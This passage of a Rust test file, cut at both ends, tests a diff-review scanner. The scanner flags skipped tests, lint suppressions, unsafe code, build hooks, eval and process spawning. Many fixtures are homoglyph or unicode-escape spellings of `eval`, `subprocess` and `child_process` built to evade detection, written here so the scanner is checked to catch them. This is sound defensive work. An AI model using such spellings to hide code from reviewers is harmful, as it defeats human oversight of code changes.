    /// `ignore` and the `)]`, at any context width, the skip is not read (the twelfth
    /// independent review's `four-u3.patch`, plain `git diff`, IR12-L-1).
    #[test]
    fn an_ignore_with_arguments_is_a_skip_and_a_bare_ignore_at_the_end_is_not() {
        let file = unplaced(
            "--- a/tests/it.rs\n+++ b/tests/it.rs\n@@ -1,9 +1,11 @@\n #[test]\n+#[ignore(not_ready)]\n fn a() {\n     assert_eq!(1 + 1, 2);\n }\n \n #[test]\n+#[cfg_attr(all(), ignore(flaky))]\n fn d() {\n     assert_eq!(2 + 2, 4);\n }\n",
        )
        .remove(0);
        assert_eq!(
            found(&file),
            [
                (S::TestSkipped, Basis::Lexical, 2),
                (S::TestSkipped, Basis::Lexical, 8)
            ]
        );
        let cfgu0 = unplaced(
            "--- a/tests/slow.rs\n+++ b/tests/slow.rs\n@@ -2,2 +2,8 @@\n-#[should_panic(\n-    expected = \"a very long expected panic message that makes rustfmt wrap the attribute over lines\"\n+#[cfg_attr(\n+    any(\n+        target_os = \"windows\",\n+        target_os = \"macos\",\n+        target_arch = \"wasm32\",\n+        target_env = \"musl\"\n+    ),\n+    ignore\n",
        )
        .remove(0);
        assert_eq!(found(&cfgu0), []);
        // Vesper, round 18 (VD3R18-M-1, `direct.rs` and `cfg.rs`, as `git diff -U0` wrote
        // them): in `discard! { … }` the attribute's opening parenthesis goes on as
        // `NOT_A_SKIP` and `)]`; it compiles and skips nothing
        for line in ["#[ignore(", "#[cfg_attr(all(), ignore("] {
            let honest = unplaced(&format!(
                "--- a/tests/d.rs\n+++ b/tests/d.rs\n@@ -5 +5 @@ fn main() {{\n-        #[allow(\n+        {line}\n"
            ))
            .remove(0);
            assert_eq!(found(&honest), [], "{line}");
        }
        let reason = unplaced(
            "--- a/tests/slow.rs\n+++ b/tests/slow.rs\n@@ -2,2 +2,8 @@\n-#[should_panic(\n-    expected = \"a very long expected panic message that makes rustfmt wrap the attribute over lines\"\n+#[cfg_attr(\n+    any(\n+        target_os = \"windows\",\n+        target_os = \"macos\",\n+        target_arch = \"wasm32\",\n+        target_env = \"musl\"\n+    ),\n+    ignore = \"slow on these platforms\"\n",
        )
        .remove(0);
        assert_eq!(found(&reason), []);
        // with the `)]` in the hunk it is whole, and a skip
        let reason = unplaced(
            "--- a/tests/slow.rs\n+++ b/tests/slow.rs\n@@ -1,4 +1,10 @@\n #[test]\n-#[should_panic(\n-    expected = \"a very long expected panic message that makes rustfmt wrap the attribute over lines\"\n+#[cfg_attr(\n+    any(\n+        target_os = \"windows\",\n+        target_os = \"macos\",\n+        target_arch = \"wasm32\",\n+        target_env = \"musl\"\n+    ),\n+    ignore = \"slow on these platforms\"\n )]\n",
        )
        .remove(0);
        assert_eq!(found(&reason), [(S::TestSkipped, Basis::Hunk, 2)]);
    }

    /// A second section for the same path (seventh independent review, IR7-H-2). Plain
    /// `git apply` 2.56.0 applies both sections to the one file ("Checking patch src/n.rs..."
    /// twice, rc 0), the result is the call `opt.unwrap\n();` and rustc compiles it.
    ///
    /// This test pinned the answer of the branch before it stood on release 0.8.4, and said
    /// that after the rebase `parse` must refuse this patch. It does not: the parser of 0.8.4
    /// refuses one path in several sections except where Git applies them one after the
    /// other, and a change in place after a section that wrote the path is such an exception
    /// (measured at integration, 2026-11-17: the 0.8.4 binary ranks this patch as two files).
    /// Since 2026-11-18 such sections are also read as one file in the patch's reading
    /// ([`CarriedShares`]), and the call is found on the first section, where its line is.
    ///
    /// Each section read alone, as the only file of its patch (`file_evidence`), still has
    /// nothing: the first section ends on `.unwrap`, which is
    /// no evidence by itself (a field can have that name), and the second begins with `();`.
    /// (Round 15 reported the call at the end of the first section; that reading also made
    /// a spawn of a return type named `Command`, and is gone. A rename of a file the patch
    /// creates, followed by a change to the new name, is not another way to this: plain Git
    /// refuses it, "src/n.rs: No such file or directory".)
    #[test]
    fn a_second_section_for_one_path_is_two_files_until_the_parser_refuses_it() {
        let files = unplaced(
            "diff --git a/src/n.rs b/src/n.rs\nnew file mode 100644\n--- /dev/null\n+++ b/src/n.rs\n@@ -0,0 +1,2 @@\n+pub fn f(opt: Option<u32>) -> u32 {\n+    let v = opt.unwrap\ndiff --git a/src/n.rs b/src/n.rs\n--- a/src/n.rs\n+++ b/src/n.rs\n@@ -9,0 +3,3 @@\n+    ();\n+    v\n+}\n",
        );
        assert_eq!(files.len(), 2);
        assert_eq!(
            (files[0].path.as_str(), files[1].path.as_str()),
            ("src/n.rs", "src/n.rs")
        );
        assert_eq!(found(&files[0]), []);
        assert_eq!(found(&files[1]), []);
        // In the patch, the two sections are also one file.
        let shares = CarriedShares::of(&files);
        let (first, _) = file_evidence_marked(&files[0], shares.share(0));
        let first: Vec<_> = first.iter().map(|e| (e.signal, e.side, e.line)).collect();
        assert_eq!(first, [(S::PanicPathAdded, Side::New, 2)]);
        assert_eq!(file_evidence_marked(&files[1], shares.share(1)).0, []);
    }

    /// The texts of a file are found in a time that goes with the number of its hunks. A
    /// patch that is all pairs of touching hunks has a run for each pair, and each run that a
    /// number makes is looked for among the runs already made: with a search of all of them
    /// (as this round first had it) 165,000 pairs did not finish in two minutes, where the
    /// round before took three seconds. A run is looked for among the runs that begin with
    /// its first hunk, five at most.
    #[test]
    fn the_texts_of_a_file_of_pairs_cost_what_it_is_long() {
        const PAIRS: usize = 60_000;
        let spent = within_deadline(|| {
            let mut patch = String::from("--- a/src/big.rs\n+++ b/src/big.rs\n");
            for pair in 0..PAIRS {
                let (old, new) = (10 + 20 * pair, 10 + 22 * pair);
                let _ = write!(
                    patch,
                    "@@ -{old},1 +{new},2 @@\n ctx\n+a();\n@@ -{},1 +{},2 @@\n ctx\n+b();\n",
                    old + 1,
                    new + 2
                );
            }
            let file = unplaced(&patch).remove(0);
            let start = ScanClock::start();
            let texts = texts(&file);
            let spent = start.elapsed();
            // every hunk alone, and one run for each pair
            assert_eq!(texts.len(), 3 * PAIRS);
            assert_eq!(texts[2 * PAIRS].hunks, [0, 1]);
            spent
        });
        // A debug build takes a few tenths of a second; the search of every run took minutes.
        assert!(spent < COST_BOUND, "{spent:?}");
    }

    /// The frozen reading of release 0.8.4 makes its hits not read now, and a union is read now
    /// when either reading is ([`Evidence::read_now`]). No patch of the comparison corpus has an
    /// item that reading alone finds, so the reader is held where it makes its hits.
    #[test]
    fn an_item_only_the_0_8_4_reading_finds_reads_floor_only() {
        let file = parse("--- a/x.py\n+++ b/x.py\n@@ -1,1 +1,2 @@\n a\n+b\n").unwrap();
        let floor = hits_of_items(
            &file[0].patch_twin.hunks[0],
            &[(Side::New, S::ProcessSpawn, 2, false)],
        );
        assert_eq!(floor.len(), 1);
        assert!(!floor[0].read_now, "the 0.8.4 reading's hit reads now");
        assert!(
            !unite(&floor, &[])[0].read_now,
            "a union of floor hits reads now"
        );
        let now = Hit {
            read_now: true,
            ..floor[0]
        };
        for united in [unite(&floor, &[now]), unite(&[now], &floor)] {
            assert_eq!(united.len(), 1);
            assert!(
                united[0].read_now,
                "a union with a current hit does not read now"
            );
        }
    }

    /// The listed floor exception of OD-E (T-08): `#[allow(` in a Rust comment or string
    /// switches nothing off, so no reading reports it, the readings of releases 0.8.3 and 0.8.4
    /// included; the attribute in code still is a suppression, in every reading.
    #[test]
    fn a_rust_allow_in_a_comment_or_a_string_is_no_suppression() {
        let lines = [
            "// see #[allow(dead_code)] note",
            "let s = \"#[allow(unused)]\";",
            "/* #![allow(clippy::all)] */",
            "let r = r#\"#[allow(x)]\"#;",
            "#[allow(dead_code)]",
        ];
        for top in [false, true] {
            let file = if top {
                let mut text = String::from("--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,5 @@\n");
                for line in lines {
                    let _ = writeln!(text, "+{line}");
                }
                parse(&text).unwrap().remove(0)
            } else {
                added("src/x.rs", &lines)
            };
            let at: Vec<u32> = file_evidence(&file)
                .iter()
                .filter(|e| e.signal == S::CheckSuppressed)
                .map(|e| e.line)
                .collect();
            let code = if top { 5 } else { 6 };
            assert_eq!(at, [code], "check_suppressed lines (created file: {top})");
            let kinds = FileKinds::of(&file);
            assert_eq!(hunk_signals(&file, 0), Some(vec![S::CheckSuppressed]));
            assert_eq!(
                hunk_signals_alone(&file, 0, &kinds),
                Some(vec![S::CheckSuppressed])
            );
            let kind = FileKind::readings(&file).remove(0);
            let hunk = &file.patch_twin.hunks[0];
            let legacy: Vec<u32> = legacy_hits(hunk, &kind.legacy_rules(), &legacy_views(hunk))
                .iter()
                .map(|hit| hit.number)
                .collect();
            assert_eq!(legacy, [code], "the reading of 0.8.3 (created file: {top})");
        }
    }

    /// The second listed floor exception of OD-E: `r#unsafe` is an identifier named `unsafe`,
    /// not the keyword, in every reading; the keyword beside it, or `r#` that starts no
    /// identifier, is still unsafe code.
    #[test]
    fn a_raw_identifier_named_unsafe_is_not_unsafe_code() {
        for line in [
            "let r#unsafe = 1;",
            "f(r#unsafe);",
            "x.r#unsafe()",
            "let r#unsafe_x = 2;",
        ] {
            assert_eq!(signals(&added("src/x.rs", &[line])), [], "{line}");
        }
        for line in [
            "unsafe { f() }",
            "let r#unsafe = 1; unsafe { f() }",
            "bar#unsafe { f() }",
        ] {
            assert_eq!(
                signals(&added("src/x.rs", &[line])),
                [S::UnsafeAdded],
                "{line}"
            );
        }
    }

    /// Cargo's `[lints]` tables and the compiler flags of its configuration switch lints off
    /// (F2b): a key whose value is the string `allow`, in every quoting TOML has, and `-A`,
    /// `--allow`, `--cap-lints allow` in a string of flags, also on a line of an array over
    /// lines. Not: another level, a comment, a key named `allow`, a string that does not close,
    /// a near spelling, the same text in a file that is not Cargo's.
    #[test]
    fn a_lint_allowed_in_cargo_is_a_suppression_in_every_quoting() {
        let on = |path: &str, line: &str| -> Vec<u32> {
            file_evidence(&added(path, &[line]))
                .iter()
                .filter(|e| e.signal == S::CheckSuppressed)
                .map(|e| e.line)
                .collect()
        };
        for line in [
            r#"dead_code = "allow""#,
            "dead_code = 'allow'",
            r#"dead_code = """allow""""#,
            "dead_code = '''allow'''",
            r#"dead_code = "allow""#,
            r#"dead_code = "allow""#,
            r#""dead_code" = "allow""#,
            r#"lints.rust.dead_code = "allow""#,
            r#"all = { level = "allow", priority = -1 }"#,
            "all = {level='allow'}",
            r#"dead_code = "allow" # until the next release"#,
            r#"rustflags = ["-A", "dead_code"]"#,
            r#"rustflags = ["-Awarnings"]"#,
            r#"rustflags = "-C opt-level=2 -A warnings""#,
            r#"rustflags = ["--allow=unused"]"#,
            r#"rustflags = ["--allow", "unused"]"#,
            r#"rustflags = ["--cap-lints=allow"]"#,
            r#"rustflags = ["--cap-lints", "allow"]"#,
            "rustflags = ['--cap-lints allow']",
            r#"    "-Awarnings","#,
        ] {
            for path in [
                "Cargo.toml",
                "crates/x/Cargo.toml",
                ".cargo/config.toml",
                "ws/.cargo/config",
            ] {
                assert_eq!(on(path, line), [2], "{line} in {path}");
            }
        }
        for line in [
            r#"dead_code = "warn""#,
            r#"dead_code = { level = "deny" }"#,
            r#"# dead_code = "allow""#,
            r#"x = "deny" # "allow""#,
            "allow = true",
            r#"allow = ["x"]"#,
            r#"description = "use -A to allow""#,
            r#"rustflags = ["-D", "warnings"]"#,
            r#"rustflags = ["--cap-lints=warn"]"#,
            r#"rustflags = ["--cap-lints", "warn"]"#,
            r#"dead_code = """"#,
            r#"dead_code = "allow"#,
            r#"dead_code = "\q" b = "allow""#,
            r#"dead_code = "allowed""#,
            r#"dead_code = "Allow""#,
        ] {
            assert_eq!(on("Cargo.toml", line), [], "{line}");
        }
        for path in [
            "pyproject.toml",
            "config.toml",
            "x/config.toml",
            ".cargo/other.toml",
            "Cargo.lock",
            "src/x.rs",
        ] {
            assert_eq!(on(path, r#"dead_code = "allow""#), [], "{path}");
        }
    }

    /// A TOML literal string `'allow'` and a basic one `"allow"` read the same (F2b).
    #[test]
    fn a_toml_literal_allow_and_a_basic_allow_read_the_same() {
        let read = |line: &str| -> Vec<_> {
            file_evidence(&added("Cargo.toml", &[line]))
                .iter()
                .map(|e| (e.signal, e.basis, e.line, e.released, e.read_now))
                .collect()
        };
        let basic = read(r#"unsafe_code = "allow""#);
        // no release before 0.11.0 read Cargo's files: the item is current and not released
        assert_eq!(
            basic,
            [(S::CheckSuppressed, Basis::Lexical, 2, false, true)]
        );
        assert_eq!(read("unsafe_code = 'allow'"), basic);
    }

    /// A build script or a procedural macro declared in Cargo's manifest is a build hook (F2b),
    /// beside `build.rs` itself (kept). Not: `build = false`, another key that holds the word,
    /// a comment, the table header `[build]` of Cargo's configuration, another file.
    #[test]
    fn a_cargo_build_script_or_proc_macro_is_a_build_hook() {
        let hooks = |path: &str, line: &str| -> Vec<u32> {
            file_evidence(&added(path, &[line]))
                .iter()
                .filter(|e| e.signal == S::BuildHook)
                .map(|e| e.line)
                .collect()
        };
        for line in [
            r#"build = "build.rs""#,
            "build = 'tools/gen.rs'",
            "build = true",
            r#"  build   =   "b.rs""#,
            r#"package.build = "b.rs""#,
            r#""build" = "b.rs""#,
            "proc-macro = true",
            "proc_macro = true",
            "lib.proc-macro = true",
        ] {
            assert_eq!(hooks("Cargo.toml", line), [2], "{line}");
            assert_eq!(hooks("crates/m/Cargo.toml", line), [2], "{line}");
        }
        for line in [
            "build = false",
            "proc-macro = false",
            r#"build-dependencies = "1""#,
            r#"rebuild = "x""#,
            r#"# build = "build.rs""#,
            "[build]",
            r#"build.rustflags = ["-Cx"]"#,
        ] {
            assert_eq!(hooks("Cargo.toml", line), [], "{line}");
        }
        assert_eq!(hooks(".cargo/config.toml", r#"build = "b.rs""#), []);
        assert_eq!(hooks("pyproject.toml", r#"build = "b.rs""#), []);
        assert_eq!(hooks("build.rs", "fn main() {}"), [2]);
    }

    // ---- KI-394 (lane UNI-4): the second reading of a Python or JavaScript line ----

    /// The keywords of Python 3.15.2 (`keyword.kwlist`, and `True`, `False`, `None` are among
    /// them) and the reserved words of ECMA-262 (with `true`, `false`, `null`, and the words
    /// reserved in strict code): a name part of a token is never one of them.
    const PYTHON_KEYWORDS: &[&str] = &[
        "False", "None", "True", "and", "as", "assert", "async", "await", "break", "class",
        "continue", "def", "del", "elif", "else", "except", "finally", "for", "from", "global",
        "if", "import", "in", "is", "lambda", "nonlocal", "not", "or", "pass", "raise", "return",
        "try", "while", "with", "yield",
    ];
    const JS_RESERVED: &[&str] = &[
        "await",
        "break",
        "case",
        "catch",
        "class",
        "const",
        "continue",
        "debugger",
        "default",
        "delete",
        "do",
        "else",
        "enum",
        "export",
        "extends",
        "false",
        "finally",
        "for",
        "function",
        "if",
        "import",
        "in",
        "instanceof",
        "new",
        "null",
        "return",
        "super",
        "switch",
        "this",
        "throw",
        "true",
        "try",
        "typeof",
        "var",
        "void",
        "while",
        "with",
        "yield",
        "let",
        "static",
        "implements",
        "interface",
        "package",
        "private",
        "protected",
        "public",
    ];

    /// Vesper's condition 1 (lane UNI-4, ruling 0): the second reading is rule-aware, and covers
    /// every rule it could. Every token of every Python and JavaScript rule of [`RULES`] that
    /// reads code has exactly one marked form in [`SPELLED_PYTHON`] or [`SPELLED_JS`], each
    /// marked form belongs to a token, and its braces hold exactly the runs of name characters
    /// that are not a keyword of the language: a rule given a token without its mark makes this
    /// fail. The import rule's keywords are marked the same way ([`IMPORT_KEYWORDS`]).
    #[test]
    fn every_python_and_js_token_has_its_name_parts_marked() {
        // a rule of every file that reads code by tokens would reach Python and JavaScript files
        // with no marked forms (the Claude reviewer, lane UNI-4 review 1, L3): none may exist
        for rule in RULES {
            assert!(
                !(rule.scope == Scope::Any
                    && rule.view == View::Code
                    && matches!(rule.matches, Match::Tokens(_))),
                "a rule of any file reads code by tokens: {:?}",
                rule.signal
            );
        }
        for (language, table, keywords) in [
            (Language::Python, SPELLED_PYTHON, PYTHON_KEYWORDS),
            (Language::JavaScript, SPELLED_JS, JS_RESERVED),
        ] {
            let mut used = vec![false; table.len()];
            let admits =
                |r: &&Rule| matches!(r.scope, Scope::Languages(ls) if ls.contains(&language));
            for rule in RULES.iter().filter(admits) {
                let Match::Tokens(tokens) = rule.matches else {
                    continue;
                };
                if rule.view != View::Code {
                    continue;
                }
                for token in tokens {
                    let at: Vec<usize> = (0..table.len())
                        .filter(|&i| crate::spelled::marks(table[i], token))
                        .collect();
                    assert_eq!(at.len(), 1, "{language:?} {token}: one marked form");
                    used[at[0]] = true;
                    assert_eq!(spelled_token(language, token), Some(table[at[0]]));
                }
            }
            assert!(
                used.iter().all(|u| *u),
                "{language:?}: a marked form no rule has"
            );
            for marked in table {
                // the runs of name characters, each with whether it is in braces
                let (mut run, mut in_braces, mut runs) = (String::new(), false, Vec::new());
                for c in marked.chars().chain(std::iter::once(' ')) {
                    if c.is_ascii_alphanumeric() || c == '_' {
                        run.push(c);
                        continue;
                    }
                    if !run.is_empty() {
                        runs.push((std::mem::take(&mut run), in_braces));
                    }
                    match c {
                        '{' => in_braces = true,
                        '}' => in_braces = false,
                        _ => {}
                    }
                }
                for (word, marked_name) in runs {
                    assert_eq!(
                        marked_name,
                        !keywords.contains(&word.as_str()),
                        "{language:?} {marked}: `{word}`"
                    );
                }
            }
        }
        // `from` is no reserved word, but in an import it is a keyword node v24.22.1 refuses
        // escaped ("'from' must not contain escaped characters")
        for (marked, name) in IMPORT_KEYWORDS.iter().zip(IMPORT_NAMES) {
            assert!(crate::spelled::marks(marked, name), "{marked} {name}");
            let keyword = JS_RESERVED.contains(&name) || name == "from";
            assert_eq!(marked.starts_with('{'), !keyword, "{marked}");
        }
    }

    /// One added (or removed) line in a modified file, read alone: its items.
    fn spelled_items(path: &str, side: Side, line: &str) -> Vec<(S, Side, u32)> {
        let file = match side {
            Side::New => added(path, &[line]),
            Side::Old => removed(path, &[line]),
        };
        file_evidence(&file)
            .iter()
            .map(|e| (e.signal, e.side, e.line))
            .collect()
    }

    /// Vesper's members for condition 1: a name part in another spelling is read.
    #[test]
    fn a_name_part_in_another_spelling_is_read() {
        let item = |path: &str, side: Side, line: &str, signal: S| {
            spelled_items(path, side, line).contains(&(signal, side, 2))
        };
        for (path, side, line, signal) in [
            ("src/a.py", Side::New, "r = \u{ff45}val(y)", S::DynamicEval),
            ("src/a.py", Side::New, "r = \u{1d41e}val(y)", S::DynamicEval),
            (
                "src/a.py",
                Side::New,
                "r = \u{17f}ubprocess.run(x)",
                S::ProcessSpawn,
            ),
            (
                "src/a.py",
                Side::New,
                "raise \u{ff2e}otImplementedError",
                S::StubAdded,
            ),
            (
                "src/a.py",
                Side::Old,
                "def \u{ff54}est_x(): pass",
                S::TestRemoved,
            ),
            (
                "src/a.py",
                Side::New,
                "\u{ff53}elf.skipTest(m)",
                S::TestSkipped,
            ),
            ("src/a.js", Side::New, "x = \\u0065val(y);", S::DynamicEval),
            ("src/a.js", Side::New, "x = \\u{65}val(y);", S::DynamicEval),
            ("src/a.ts", Side::New, "x = \\u0065val(y);", S::DynamicEval),
            (
                "src/a.js",
                Side::New,
                "r = new \\u0046unction(\"x\");",
                S::DynamicEval,
            ),
            (
                "src/a.js",
                Side::New,
                "const cp = \\u0072equire(\"child_process\");",
                S::ProcessSpawn,
            ),
            ("src/a.js", Side::Old, "\\u0069t(\"n\", f);", S::TestRemoved),
        ] {
            assert!(item(path, side, line, signal), "{path}: {line:?}: not read");
        }
    }

    /// Vesper's condition 1, her negatives: a keyword, `new` or `True` spelled another way as a
    /// literal part of a token gains no item (Python 3.15.2 and node v24.22.1 refuse those lines).
    /// `ａsync def ｔest_x` is no longer among them: a stated false item (lane UNI-4 ruling 1; the
    /// member `what_the_second_reading_reports_on_text_the_interpreter_refuses`).
    #[test]
    fn a_keyword_spelled_another_way_gains_no_item() {
        // Each gains nothing: its items are the plain reading's, which every release from 0.8.3
        // to the 0.11.2 candidate gives (measured on six binaries): none, but for the `def test`
        // after a spelled `async` and the `from "child_process"` after a spelled `import`.
        for (path, side, line, plain) in [
            ("src/a.py", Side::New, "\u{ff41}ssert True", None),
            ("src/a.py", Side::New, "assert \u{ff34}rue", None),
            (
                "src/a.py",
                Side::New,
                "\u{ff52}aise NotImplementedError",
                None,
            ),
            (
                "src/a.py",
                Side::Old,
                "\u{ff44}ef \u{ff54}est_x(): pass",
                None,
            ),
            (
                "src/a.py",
                Side::Old,
                "\u{ff41}sync def test_x(): pass",
                Some(S::TestRemoved),
            ),
            ("src/a.py", Side::New, "self.assertTrue(\u{ff34}rue)", None),
            (
                "src/a.js",
                Side::New,
                "r = \\u006eew Function(\"x\");",
                None,
            ),
            (
                "src/a.js",
                Side::New,
                "expect(\\u0074rue).toBe(true);",
                None,
            ),
            (
                "src/a.js",
                Side::New,
                "import cp fr\\u006fm \"child_process\";",
                None,
            ),
            (
                "src/a.js",
                Side::New,
                "\\u0069mport cp from \"child_process\";",
                Some(S::ProcessSpawn),
            ),
        ] {
            let plain: Vec<(S, Side, u32)> = plain.into_iter().map(|s| (s, side, 2)).collect();
            assert_eq!(
                spelled_items(path, side, line),
                plain,
                "{path}: {line:?}: a keyword so spelled gained an item"
            );
        }
    }

    /// Lane UNI-4 ruling 1, row 2 (Vesper's members, verbatim: "Positive Python:
    /// `ａnd = 1; r = ｅval(y)` must report `dynamic_eval`"; "Positive JavaScript: an accepted
    /// property form such as `x.\u0069f; r = \u0065val(y)` must still report `dynamic_eval`"), and
    /// Astra's fixture: a name `ａnd` assigned and `self.ｓkipTest("fixture")` called, on one line as
    /// on two. Python 3.15.2 and node v24.22.1 run each (the reference table holds their answers):
    /// a keyword spelled outside a token's marked span vetoes nothing.
    #[test]
    fn a_spelled_keyword_beside_a_spelled_call_leaves_the_call_read() {
        assert!(
            spelled_items("src/a.py", Side::New, "\u{ff41}nd = 1; r = \u{ff45}val(y)").contains(&(
                S::DynamicEval,
                Side::New,
                2
            )),
            "Python: a spelled `and` beside a spelled call vetoed the call"
        );
        assert!(
            spelled_items("src/a.js", Side::New, "x.\\u0069f; r = \\u0065val(y);").contains(&(
                S::DynamicEval,
                Side::New,
                2
            )),
            "JavaScript: an escaped `if` beside an escaped call vetoed the call"
        );
        let one_line = added(
            "tests/test_a.py",
            &["\u{ff41}nd = 1; self.\u{ff53}kipTest(\"fixture\")"],
        );
        let two_lines = added(
            "tests/test_a.py",
            &["\u{ff41}nd = 1", "self.\u{ff53}kipTest(\"fixture\")"],
        );
        assert!(
            signals(&one_line).contains(&S::TestSkipped),
            "Astra's fixture on one line: no test_skipped"
        );
        assert!(
            signals(&two_lines).contains(&S::TestSkipped),
            "Astra's fixture on two lines: no test_skipped"
        );
    }

    /// Lane UNI-4 ruling 1, rows 4 and 6: what the second reading reports on text the interpreter
    /// refuses, a stated limit. Each line is refused by Python 3.15.2 (`compile`) and reported
    /// by this build and by no release: a spelled keyword outside the token (`ａsync def ｔest_x`,
    /// `ｎot ｅval(y)`, `r = ｅval(y) ｉf c ｅlse d`), a fold to `_` at the start of a name, which
    /// Python refuses there (`m = ＿_import__(n)`), and a combining mark before a spelled token
    /// (`r = ́subproceｓｓ.run(x)`, the KI-379 rule for a mark that starts no name).
    #[test]
    fn what_the_second_reading_reports_on_text_the_interpreter_refuses() {
        for (path, side, line, signal) in [
            (
                "src/a.py",
                Side::Old,
                "\u{ff41}sync def \u{ff54}est_x(): pass",
                S::TestRemoved,
            ),
            (
                "src/a.py",
                Side::New,
                "\u{ff4e}ot \u{ff45}val(y)",
                S::DynamicEval,
            ),
            (
                "src/a.py",
                Side::New,
                "r = \u{ff45}val(y) \u{ff49}f c \u{ff45}lse d",
                S::DynamicEval,
            ),
            (
                "src/a.py",
                Side::New,
                "m = \u{ff3f}_import__(n)",
                S::DynamicEval,
            ),
            (
                "src/a.py",
                Side::New,
                "r = \u{301}subproce\u{ff53}\u{ff53}.run(x)",
                S::ProcessSpawn,
            ),
        ] {
            assert!(
                spelled_items(path, side, line).contains(&(signal, side, 2)),
                "the stated limit no longer holds: {line:?} is not reported"
            );
        }
    }

    /// Vesper's condition 1, the rest: a handler's keyword so spelled (`ｅxcept`, an escaped
    /// `catch`) has no second reading, and a spelling in a string or a comment is not code.
    #[test]
    fn a_spelled_handler_keyword_and_a_spelling_in_a_string_gain_nothing() {
        // a handler's keyword so spelled: `ｅxcept` and `c\u0061tch` have no second reading
        let python = parse("--- a/a.py\n+++ b/a.py\n@@ -1,1 +1,5 @@\n x\n+try:\n+    f()\n+\u{ff45}xcept:\n+    pass\n")
            .unwrap()
            .remove(0);
        assert!(
            !signals(&python).contains(&S::ErrorSwallowed),
            "Python: ｅxcept"
        );
        let js = added("src/a.js", &["try { f() } c\\u0061tch (e) {}"]);
        assert!(
            !signals(&js).contains(&S::ErrorSwallowed),
            "JavaScript: c\\u0061tch"
        );
        // a spelling in a string or a comment is not code
        for (path, line) in [
            ("src/a.py", "x = \"\u{ff45}val(y)\""),
            ("src/a.py", "x = 1  # \u{ff45}val(y)"),
            ("src/a.js", "x = \"\\u0065val(y)\";"),
            ("src/a.js", "x = 1; // \\u0065val(y)"),
        ] {
            assert_eq!(spelled_items(path, Side::New, line), [], "{path}: {line:?}");
        }
    }

    /// Vesper's condition 2, at the rules: an escape the decoder must leave as written gains no
    /// item (node v24.22.1 refuses each line or reads another name). Plants that break each of
    /// these turn this red by the line's own words.
    #[test]
    fn an_escape_left_as_written_gains_no_item() {
        for line in [
            "x = \\\\u0065val(y);",
            "x = e\\u{}val(y);",
            "x = \\u65val(y);",
            "x = \\u{65val(y);",
            "x = \\u{110065}val(y);",
            "x = \\u{100000065}val(y);",
            "x = \\u00e9eval(y);",
        ] {
            assert_eq!(spelled_items("src/a.js", Side::New, line), [], "{line:?}");
        }
    }

    /// Vesper's condition 3: the second reading writes no newline and keeps each line where it
    /// is, so an item stands on its own side and line however the spellings change the line's
    /// length (a fold of three bytes to four letters, an escape of six bytes to one).
    #[test]
    fn a_second_reading_item_keeps_its_side_and_line() {
        let text = "--- a/a.py\n+++ b/a.py\n@@ -1,4 +1,5 @@\n x\n-def \u{ff54}est_a(): pass\n \
                    y\n+v = \u{2167}\u{2167}\n+r = \u{2167}; \u{ff45}val(y)\n z\n";
        let file = parse(text).unwrap().remove(0);
        let items: Vec<(S, Side, u32)> = file_evidence(&file)
            .iter()
            .map(|e| (e.signal, e.side, e.line))
            .collect();
        assert_eq!(
            items,
            [
                (S::TestRemoved, Side::Old, 2),
                (S::DynamicEval, Side::New, 4)
            ],
            "a second-reading item left its side or its line"
        );
        let text = "--- a/a.js\n+++ b/a.js\n@@ -1,2 +1,4 @@\n x\n+\\u0078\\u{78}\\u0078;\n+x = \
                    \\u0065val(y);\n z\n";
        let file = parse(text).unwrap().remove(0);
        let items: Vec<(S, Side, u32)> = file_evidence(&file)
            .iter()
            .map(|e| (e.signal, e.side, e.line))
            .collect();
        assert_eq!(
            items,
            [(S::DynamicEval, Side::New, 3)],
            "a second-reading item left its side or its line"
        );
    }

    /// Vesper's conditions 4 and 5: the two readings are united by the item's identity (side,
    /// signal, line) before the list is chosen: a line both read is one item, the plain
    /// reading's (marked released where 0.8.3 had the signal); every item the plain reading
    /// finds stays (`ｘeval(` and `ｘself.skipTest(` are the plain reading's KI-379 items though the
    /// second reading reads `xeval` and `xself`); an item only the second reading finds is new,
    /// never 0.8.3's.
    #[test]
    fn the_second_reading_adds_to_the_plain_one_and_its_items_are_new() {
        let marked = |file: &ReviewFile| -> Vec<(S, u32, bool)> {
            let (items, released) = file_evidence_marked(file, Share::Own);
            items
                .iter()
                .zip(released)
                .map(|(e, r)| (e.signal, e.line, r))
                .collect()
        };
        assert_eq!(
            marked(&added("src/a.py", &["r = eval(x) + \u{ff45}val(y)"])),
            [(S::DynamicEval, 2, true)]
        );
        assert_eq!(
            marked(&added("src/a.py", &["r = \u{ff45}val(y)"])),
            [(S::DynamicEval, 2, false)],
            "an item only the second reading finds was marked as release 0.8.3's"
        );
        assert_eq!(
            marked(&added("src/a.py", &["r = \u{ff58}eval(y)"])),
            [(S::DynamicEval, 2, true)],
            "the plain reading's item stays"
        );
        // A signal 0.8.3 did not have, which no reading kept for the floor finds again: the plain
        // reading of this version alone gives the item (KI-379: `ｘself` is `xself` to Python).
        assert_eq!(
            marked(&added("src/a.py", &["\u{ff58}self.skipTest(m)"])),
            [(S::TestSkipped, 2, false)],
            "the plain reading's item stays (a signal of this version only)"
        );
        assert_eq!(
            marked(&added("src/a.js", &["x = eval(a) + \\u0065val(y);"])),
            [(S::DynamicEval, 2, true)]
        );
        assert_eq!(
            marked(&added("src/a.js", &["x = \\u0065val(y);"])),
            [(S::DynamicEval, 2, false)]
        );
        assert_eq!(
            marked(&added("src/a.js", &["x = \\u{78}eval(y);"])),
            [(S::DynamicEval, 2, true)],
            "the plain reading's item stays (KI-395)"
        );
    }

    /// Vesper's flooding member (condition 5): 33 lines the second reading alone reads, then a
    /// plain released item and then the first item of another signal. The list of 32 keeps the
    /// released item and the other signal's first item, says it is cut, and the score and the
    /// signals count every item, as for the same file with the calls spelled plainly. The stated
    /// limit: a later place of a signal the list already shows can be left out (the second
    /// `skipTest` here).
    #[test]
    fn second_reading_items_cannot_push_a_released_item_or_a_signal_off_the_list() {
        let file = |spelled: bool| {
            let mut lines: Vec<String> = (0..33)
                .map(|i| {
                    if spelled {
                        format!("r{i} = \u{ff45}val(y)")
                    } else {
                        format!("r{i} = eval(y)")
                    }
                })
                .collect();
            lines.push("os.system(c)".to_owned());
            lines.push("self.skipTest(m)".to_owned());
            lines.push("self.skipTest(n)".to_owned());
            let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
            created("tests/test_a.py", &lines)
        };
        let ranked = crate::rank::RankedFile::scored(&file(true));
        let listed: Vec<(S, u32)> = ranked.evidence.iter().map(|e| (e.signal, e.line)).collect();
        assert_eq!(listed.len(), 32);
        assert!(ranked.evidence_truncated);
